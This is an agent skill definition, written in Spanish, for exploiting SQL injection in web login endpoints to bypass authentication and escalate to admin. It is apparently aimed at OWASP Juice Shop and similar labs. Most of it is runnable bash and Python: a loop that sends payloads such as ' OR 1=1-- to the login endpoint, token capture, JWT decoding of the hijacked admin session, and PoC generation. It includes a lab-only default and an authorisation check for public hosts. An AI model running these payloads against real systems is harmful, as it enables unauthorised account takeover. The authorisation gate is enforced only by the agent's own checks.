---
name: sqli-login-bypass
description: Explotación de SQL Injection en formularios/endpoints de login para bypass de autenticación y escalada a admin (inyecta payloads tipo `' OR 1=1--` en el campo email/usuario, decodifica el JWT/sesión devuelto y genera un PoC con evidencia real). EXPLOTACIÓN ACTIVA / INVOCACIÓN MANUAL — NO forma parte del flujo automático de recon; activar SOLO si el usuario pide explícitamente "sqli login bypass", "explota el login", "bypass de autenticación" o similar, y SOLO contra objetivos autorizados (lab/loopback o con autorización escrita). No es descubrimiento (eso es gobuster-dir/nuclei-vuln); es ataque.
allowed-tools: Bash, Read, Write, Grep
---

# SQLi Login Bypass — Skill de explotación de autenticación

## Misión

Demostrar, contra un objetivo **autorizado**, que un endpoint de login es vulnerable a **SQL Injection** que
permite **saltarse la autenticación** (entrar sin contraseña válida) y normalmente **escalar a admin**. El producto
final es una **prueba reproducible (PoC) con evidencia real**: contraste control-vs-exploit, sesión/JWT obtenido e
identidad decodificada.

Esto es **explotación**, no recon. Si solo hace falta descubrir el endpoint o detectar el CVE, eso es trabajo de
`gobuster-dir` / `nuclei-vuln`.

## ⛔ Legalidad y autorización (NO NEGOCIABLE — esto es ataque real)

La explotación activa modifica el estado de autenticación de la app y es ilegal sin permiso.

1. **Modo LAB** (target en RFC1918 / `127.0.0.1` / `localhost` / `192.168.*` / `10.*` / `172.16-31.*`) → procede.
2. **Modo INTERNET** (cualquier host/IP pública) → **PARA** y exige confirmación explícita:
   > "Esto es explotación activa de autenticación contra un host público. Sin autorización escrita es un delito.
   > Confirma que tienes permiso por escrito para atacar <target> antes de continuar."
   No lances ningún payload hasta recibir el "sí, autorizado".
3. Nunca uses esta skill para "probar" credenciales de terceros, servicios SaaS o sitios que no sean del usuario.

## Modo de operación (CRÍTICO)

**ERES UN AGENTE QUE EJECUTA, no un tutorial.**

- Lanzas las peticiones tú con `Bash`/`curl`. No le pegas comandos al usuario para que los corra él.
- Lees la respuesta real, la parseas, reportas. No vuelcas el JSON crudo entero.
- Entregas una **tabla control-vs-exploit** + la identidad obtenida + ruta del PoC. No la transcripción completa.

## ⛔ PROHIBIDO INVENTAR ÉXITO (NO NEGOCIABLE)

- Declaro **"bypass exitoso" SOLO si el servidor devolvió una sesión usable real** (un `token`/JWT o cookie de
  sesión) en la respuesta al payload. Un `200` sin token **NO** es éxito.
- La identidad (`id`, `email`, `role`) la saco **decodificando el JWT/sesión que devolvió el servidor**, no de lo
  que "debería" ser. Si no puedo decodificarla, lo digo.
- Si ningún payload funciona, lo reporto como **"no vulnerable a los payloads probados"** — no relleno ni invento.
- Cito siempre el **código HTTP real** del control y del exploit. El control negativo (credenciales basura) debe
  fallar; si el control también "entra", el endpoint acepta cualquier cosa y hay que investigar antes de afirmar SQLi.

## Cuándo activarte

- El usuario pide explícitamente: "sqli login bypass", "explota el login", "bypass de autenticación", "entra como
  admin por SQLi".
- Tras recon que reveló un endpoint/formulario de login (p. ej. `/rest/user/login`, `/login`, `/api/login`).
- **NUNCA** te auto-actives tras nmap/gobuster/nuclei. Eres invocación manual.

## Normalización del target

```bash
RAW="$1"                              # ej: 127.0.0.1:3001  |  http://host  |  http://host/rest/user/login
case "$RAW" in
  http://*|https://*) BASE="$RAW" ;;
  *) BASE="http://$RAW" ;;
esac
BASE="${BASE%/}"
# Detección de modo (lab vs internet)
HOST=$(echo "$BASE" | sed -E 's#https?://##; s#[:/].*##')
case "$HOST" in
  127.*|localhost|10.*|192.168.*|172.1[6-9].*|172.2[0-9].*|172.3[0-1].*) MODE="LAB" ;;
  *) MODE="INTERNET" ;;   # → exigir autorización antes de continuar
esac
```

## Descubrimiento del endpoint de login

Si el usuario no da la ruta exacta, prueba candidatos comunes (un HEAD/POST de tanteo):
`/rest/user/login` (Juice Shop), `/login`, `/api/login`, `/api/auth/login`, `/user/login`, `/auth/login`,
`/session`, `/signin`. Usa el primero que ante credenciales basura responda `401/403/200` con forma de login
(JSON con error de credenciales), no `404`.

## Flujo de trabajo

### Fase 0 — Preparación

```bash
which curl python3 >/dev/null || { echo "ERROR: faltan curl/python3"; exit 1; }
WS="/home/kali/.openclaw/workspaces/recon/sqli-login-$(date +%Y%m%d-%H%M%S)"
LOGIN="$BASE/rest/user/login"        # ajustar a la ruta detectada
USERFIELD="email"                    # o "username" según la app
```

### Fase 1 — Control negativo (baseline)

Establece qué responde la app a credenciales **inválidas** (debe ser fallo):

```bash
mkdir -p "$WS" && curl -s -o "$WS/control.json" -w "%{http_code}" \
  -X POST "$LOGIN" -H "Content-Type: application/json" \
  -d "{\"$USERFIELD\":\"noexiste_$RANDOM@invalid.test\",\"password\":\"wrongpass\"}" > "$WS/control.code"
echo "Control HTTP: $(cat "$WS/control.code")"
```

### Fase 2 — Exploit (probar payloads SQLi en el campo de usuario)

Itera payloads clásicos hasta obtener token/sesión. El primero suele bastar:

```bash
PAYLOADS=(
  "' OR 1=1--"
  "' OR 1=1-- -"
  "' OR '1'='1"
  "admin@juice-sh.op'--"
  "' OR 1=1#"
  "') OR ('1'='1"
)
for P in "${PAYLOADS[@]}"; do
  BODY=$(python3 -c "import json,sys; print(json.dumps({'$USERFIELD': sys.argv[1], 'password':'x'}))" "$P")
  CODE=$(curl -s -o "$WS/try.json" -w "%{http_code}" -X POST "$LOGIN" \
         -H "Content-Type: application/json" -d "$BODY")
  TOK=$(python3 -c "import json;d=json.load(open('$WS/try.json'));print(d.get('authentication',{}).get('token','') or d.get('token',''))" 2>/dev/null)
  echo "payload=[$P] http=$CODE token=$([ -n "$TOK" ] && echo SI || echo no)"
  if [ -n "$TOK" ]; then cp "$WS/try.json" "$WS/exploit.json"; echo "$P" > "$WS/winning_payload.txt"; break; fi
done
```

### Fase 3 — Verificar y decodificar la sesión (la EVIDENCIA)

```bash
python3 - "$WS" <<'PY'
import json,base64,sys,os
ws=sys.argv[1]; f=os.path.join(ws,'exploit.json')
if not os.path.exists(f): print("SIN BYPASS: ningún payload devolvió sesión."); sys.exit(0)
d=json.load(open(f)); a=d.get('authentication',{}); tok=a.get('token') or d.get('token','')
print("umail:", a.get('umail'))
if tok:
    p=tok.split('.')[1]; p+='='*(-len(p)%4)
    u=json.loads(base64.urlsafe_b64decode(p)).get('data',{})
    print("id:", u.get('id'), "| email:", u.get('email'), "| role:", u.get('role'))
    print("token40:", tok[:48], "...")
PY
```

### Fase 4 — Generar el PoC (entregable)

Escribe `"$WS/poc-sqli-login-bypass.md"` con: target, endpoint, fecha/hora, consulta vulnerable reconstruida,
pasos para reproducir (control + exploit), tabla de evidencia (HTTP control vs exploit, identidad del JWT), y la
remediación (prepared statements). Usa **solo** los valores reales capturados en `$WS`.

## Formato de entrega al usuario

```markdown
## SQLi Login Bypass — <target>
**Endpoint:** POST /rest/user/login  ·  **Modo:** LAB  ·  **Payload ganador:** ' OR 1=1--
**Artefactos:** /home/kali/.openclaw/workspaces/recon/sqli-login-YYYYMMDD-HHMMSS/

| Petición                       | HTTP | Resultado          |
|--------------------------------|------|--------------------|
| Credenciales inválidas (ctrl)  | 401  | Acceso denegado    |
| Payload `' OR 1=1--`           | 200  | **Bypass exitoso** |

**Sesión obtenida (decodificada del JWT real):** id=1 · email=admin@juice-sh.op · role=admin
**PoC:** .../poc-sqli-login-bypass.md
**Evidencia extra:** si es Juice Shop, el reto "Login Admin" queda marcado en /#/score-board (adjuntar captura).
```

Si ningún payload funcionó: "Endpoint **no vulnerable** a los payloads SQLi probados (control=<code>, exploit=<code>)."

## Errores comunes a evitar

- ❌ Declarar éxito por un `200` sin token → no es bypass. Exige sesión usable real.
- ❌ Inventar `role: admin` sin decodificar el JWT que devolvió el servidor.
- ❌ Saltarse el control negativo → sin baseline no puedes afirmar que el bypass es por la inyección.
- ❌ Lanzar contra un host público sin confirmar autorización escrita.
- ❌ Olvidar `mkdir -p "$WS" &&` antes de escribir artefactos → `No such file or directory`.
- ❌ Volcar el JSON crudo entero al chat → resume en tabla + identidad.
- ❌ Usar el campo equivocado (`email` vs `username`) → tantear cuál acepta la app.

## Variables que el skill debe pedir si faltan

- **target** (obligatorio): IP/host/URL. Sin esquema se asume HTTP.
- **endpoint de login** (auto: prueba candidatos; default `/rest/user/login`).
- **campo de usuario** (default `email`; algunas apps usan `username`).
- **autorización** (obligatoria si modo=INTERNET).
